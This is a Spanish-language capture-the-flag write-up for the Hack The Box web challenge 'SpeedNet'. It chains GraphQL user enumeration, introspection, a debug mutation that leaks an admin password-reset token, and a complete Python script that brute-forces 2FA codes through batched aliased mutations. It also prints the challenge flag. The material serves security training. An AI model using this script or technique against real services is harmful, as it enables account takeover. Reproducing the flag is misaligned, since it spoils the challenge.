___
Tags: #challengue #cwes
___

# SpeedNet

## Información General

Speednet es una plataforma ISP. Únase a nuestra recompensa por errores para encontrar vulnerabilidades y recuperar la bandera oculta. Pruebe utilizando el servicio de correo electrónico en http://IP:PORT/emails/ con la dirección test@email.htb

**- Dificultad:** Fácil <br>
**- Fecha de resolución:** 26/10/2026 <br>
**- Enlace:** [SpeedNet](https://app.hackthebox.com/challenges/SpeedNet?tab=play_challenge) <br>

## Listado de Vulnerabilidades Identificadas

- **Enumeración de usuarios (IDOR):** Al modificar el identificador de usuario (`userId`) en las consultas de perfil, es posible enumerar y descubrir cuentas con privilegios elevados, como el correo `admin@speednet.htb`.
    
- **Introspección de GraphQL habilitada:** El servidor permite consultar su esquema completo mediante `_schema`, lo que facilita a un atacante auditar y descubrir parámetros, argumentos y funciones ocultas.
    
- **Exposición de funciones de depuración (_Debug_) en producción:** La funcionalidad oculta revelada por la introspección (`devForgotPassword`) expone directamente el token de restablecimiento de contraseña en la respuesta HTTP.
    
- **Vulnerabilidad de fuerza bruta por abuso de _GraphQL Aliasing_:** El endpoint de autenticación de doble factor (2FA) permite agrupar múltiples intentos en una sola petición HTTP utilizando alias (como `p0`, `p1`, etc.), lo que permite burlar restricciones habituales y descifrar códigos OTP de 4 dígitos de forma ultrarrápida para robar la sesión.

## ¿Que es GraphQL?

La mayoría de las aplicaciones web modernas utilizan APIs para la comunicación con el servidor. Tradicionalmente, estas APIs son RESTful y utilizan métodos como `GET` , `POST` , `PUT` y `DELETE` .

Sin embargo, GraphQL es un lenguaje de consulta para APIs, diseñado para proporcionar capacidades de consulta y modificación de datos más eficientes. GraphQL normalmente utiliza métodos como `GET` y `POST` , y soporta dos tipos de operaciones:

`query` : Para recuperar datos.

`mutation` : para modificar datos (crear, actualizar, eliminar)

## Enumeración

Empezamos este desafío creando un nuevo usuario, una vez creado capturamos el tráfico del perfil de la pagina. En el **Request** se contempla que la consulta lleva acabo la función **GetUserProfile** y si cambiamos el **userId** a 1, se descubrirá un nuevo usuario `admin@speednet.htb`

<p align="center">
<img src="images/SpeedNet getuserprofile.png" width="600" alt="Resultado de Nmap">
</p>

Me doy cuenta que el desafío tiene preparado una pagina de mensajería vinculada a la cuenta `test@email.htb` en la siguiente url `http://154.57.164.80:41273/emails/`. Por tanto, se crea una nueva cuenta pero teniendo en cuenta este correo y activamos el 2fa.

**Creación de la cuenta**

<p align="center">
<img src="images/SpeedNet creacion de la cuenta.png" width="600" alt="Resultado de Nmap">
</p>

**Restablecer la contraseña**

A continuación explicare el proceso de recuperación de pass de una cuenta, se ingresa el correo de la cuenta que quieres recuperar.

<p align="center">
<img src="images/SpeedNettest.png" width="600" alt="Resultado de Nmap">
</p>

En el inbox nos aparecerá el siguiente enlace `http://154.57.164.80:41273/reset-password?token=<token>`, se sustituirá **speednet.htb** por la ip:puerto 154.57.164.80:41273 que nos han dado para realizar el desafío.

<p align="center">
<img src="images/SpeedNet httprec.png" width="600" alt="Resultado de Nmap">
</p>

Visitando la url, se obtiene la la pagina para restablecer la contraseña de la cuenta `test@email.htb`

<p align="center">
<img src="images/SpeedNet resetpassword.png" width="600" alt="Resultado de Nmap">
</p>

A continuación, se llevará acabo la siguiente **query**. Le pregunta directamente al esquema del servidor (`__schema`) por el tipo de mutación (`mutationType`) y le pide que devuelva una lista con el nombre de cada mutación (`name`), sus argumentos (`args`) y los tipos de datos que aceptan.

```
{
  "query": "query { __schema { mutationType { fields { name description args { name type { name } } } } } }"
}
```

Una vez que la introspección te revela el nombre exacto de la función (por ejemplo, `devForgotPassword`) y el tipo de parámetro que requiere (en este caso, un `String`)

<p align="center">
<img src="images/SpeedNet devfogorotpassword.png" width="600" alt="Resultado de Nmap">
</p>

Por tanto, se captura el tráfico cuando se clikea en **Forgot your password?** Teniendo en cuenta que sabemos que correo tenemos que intentar entrar `admin@speednet.htb`

<p align="center">
<img src="images/SpeedNet forgot.png" width="600" alt="Resultado de Nmap">
</p>

Una vez capturado nos aparecerá lo siguiente:

<p align="center">
<img src="images/SpeedNet forgot2.png" width="600" alt="Resultado de Nmap">
</p>

Anteriormente. cuando le realizamos la mutación de esta pagina nos revelo el nuevo parámetro **devForgotPassword**, lo sustituimos por **forgotPassword**, por tanto, request quedaría tal que así:

```
{"query":"\n    mutation forgotPassword($email: String!) {\n      devForgotPassword(email: $email)\n    }\n  ","variables":{"email":"admin@speednet.htb"}}
```

Se ha obtenido el token **9e50aff6-8614-4e48-ab35-b00b5eb3cdf7** para restablecer la pass de la cuenta admin.

<p align="center">
<img src="images/SpeedNet token.png" width="600" alt="Resultado de Nmap">
</p>

Como se observo anteriormente, `http://154.57.164.80:41273/reset-password?token=<token>` visitando la siguiente pagina con el token que acabamos de conseguir `http://154.57.164.80:41273/reset-password?token=e50aff6-8614-4e48-ab35-b00b5eb3cdf7` obtendremos la pagina para restablecer la pass de la cuenta.

<p align="center">
<img src="images/SpeedNetpasswdd3.png" width="600" alt="Resultado de Nmap">
</p>

Una vez actualizado la pass, intentamos ingresar `admin@speednet.htb`:`dsadsa`, pero nos encontramos que tiene el **2fa** activado.

<p align="center">
<img src="images/SpeedNet 2fa232.png" width="600" alt="Resultado de Nmap">
</p>

## Explotación

Una vez restablecido la contraseña del correo `admin@speednet.htb` se inicia sesión. Se obtendrá un código **db265c29-960f-4c68-9b16-9e210a63900d**

<p align="center">
<img src="images/SpeedNet admin inicio.png" width="600" alt="Resultado de Nmap">
</p>

A continuación, se crea el siguiente script que consiste en automatizar un ataque de fuerza bruta contra un endpoint de autenticación GraphQL aprovechando la técnica de _aliasing_ para agrupar múltiples intentos en una sola solicitud HTTP. En lugar de probar los códigos OTP uno por uno (del 0000 al 9999), el programa divide el rango en bloques de 500 y genera alias dinámicos (`p0`, `p1`, etc.), reduciendo todo el proceso a tan solo 20 peticiones totales. De esta forma, analiza las respuestas de manera ultrarrápida.

```python
import time
import requests

# Configuración del entorno (Speednet - HTB)
URL = "http://154.57.164.66:36805/graphql"
TOKEN_ID = "<Token-sesion>" Aquí se pondria la cookie de session

HEADERS = {
    "User-Agent": (
        "Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101"
        " Firefox/153.0"
    ),
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br",
    "Referer": "http://154.57.164.66:36805/2fa",
    "Content-Type": "application/json",
    "Origin": "http://154.57.164.66:36805",
    "Connection": "keep-alive",
    "Priority": "u=0",
}


def main():
  print(
      "[*] Iniciando ataque ultrarrápido por lotes de 500 usando GraphQL"
      " Aliasing..."
  )

  # Generar todas las combinaciones de 0000 a 9999
  otps = [f"{i:04d}" for i in range(10000)]
  batch_size = 500

  # Dividir en bloques de 500 elementos (total: 20 peticiones)
  batches = [otps[i : i + batch_size] for i in range(0, len(otps), batch_size)]

  for batch_idx, batch in enumerate(batches):
    print(
        f"\n[*] Enviando lote HTTP {batch_idx + 1}/{len(batches)} (OTPs:"
        f" {batch[0]} al {batch[-1]})..."
    )

    # Construir dinámicamente la consulta con 500 alias (p0, p1, p2...)
    mutation_lines = []
    for i, otp in enumerate(batch):
      line = (
          f'  p{i}: verifyTwoFactor(token: "{TOKEN_ID}", otp: "{otp}") {{'
          " token user { id email firstName lastName address phoneNumber"
          " twoFactorAuthEnabled } }"
      )
      mutation_lines.append(line)

    query = "mutation {\n" + "\n".join(mutation_lines) + "\n}"
    payload = {"query": query}

    try:
      response = requests.post(URL, json=payload, headers=HEADERS, timeout=30)

      if response.status_code == 429:
        print("[!] Rate limit detectado (HTTP 429). Esperando 2 segundos...")
        time.sleep(2)
        continue

      try:
        data = response.json()
      except ValueError:
        print("[!] Error al parsear la respuesta JSON del servidor.")
        continue

      # Comprobar los resultados de cada alias en la respuesta de GraphQL
      if "data" in data and data["data"]:
        for i, otp in enumerate(batch):
          alias_key = f"p{i}"
          result = data["data"].get(alias_key)

          # Si encuentra el token de sesión válido para este OTP
          if result and isinstance(result, dict) and result.get("token"):
            print(f"\n\n[+] ¡OTP ENCONTRADO EXITOSAMENTE! -> {otp}")
            print(f"[+] Token de Sesión (JWT):\n{result['token']}\n")
            print(f"[+] Datos del usuario: {result['user']}")
            return

      # Revisar si hay errores globales de rate limit en la respuesta
      if "errors" in data:
        err_str = str(data["errors"])
        if any(
            kw in err_str.lower()
            for kw in ["too many", "rate", "limit", "blocked"]
        ):
          print("[!] Límite de tasa detectado en los errores de GraphQL.")
          time.sleep(1)

    except requests.exceptions.RequestException as e:
      print(f"[!] Error de red en el lote: {e}")
      time.sleep(1)

    # Breve pausa opcional entre peticiones HTTP para asegurar estabilidad
    time.sleep(0.05)

  print("\n[-] Se han procesado todos los lotes sin éxito.")


if __name__ == "__main__":
  main()
```

En cuanto detecta el código correcto que devuelve el token de sesión JWT, detiene la ejecución de inmediato para mostrar las credenciales obtenidas.

<p align="center">
<img src="images/SpeedNet token sesiondasds.png" width="600" alt="Resultado de Nmap">
</p>

Una vez obtenida la cookie de sesión **eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjEsImlhdCI6MTc5MzAyMTYzMiwiZXhwIjoxNzkzMDI1MjMyfQ.Eexk5aXSCMyWzyHtuI3SXzO_ll80PB2pK45dxhVcO9k** se inicia sesión con unas de las cuentas que se creo, en el **código fuente** - **storage** - **local storage** se copiaría la cookie que se ha obtenido anteriormente. Reiniciamos la pagina obtendremos la sesión del admin

<p align="center">
<img src="images/SpeedNet codigotokenm.png" width="600" alt="Resultado de Nmap">
</p>

En el apartado **billing** se encontrará la flag del desafío.

<p align="center">
<img src="images/SpeedNet htbflag.png" width="600" alt="Resultado de Nmap">
</p>

answer: **HTB{gr4phql_3xpl01t_1n_a_nutsh3ll}**

## Conclusión

El desafío **SpeedNet** ilustra cómo la combinación de fallos de seguridad en APIs GraphQL —incluyendo la enumeración de usuarios, la introspección habilitada, la filtración de tokens de recuperación en funciones de depuración y el uso de _aliasing_ para evadir límites en la fuerza bruta del 2FA— permite encadenar vulnerabilidades críticas para lograr la toma total de la cuenta de administrador y recuperar la bandera oculta del reto.
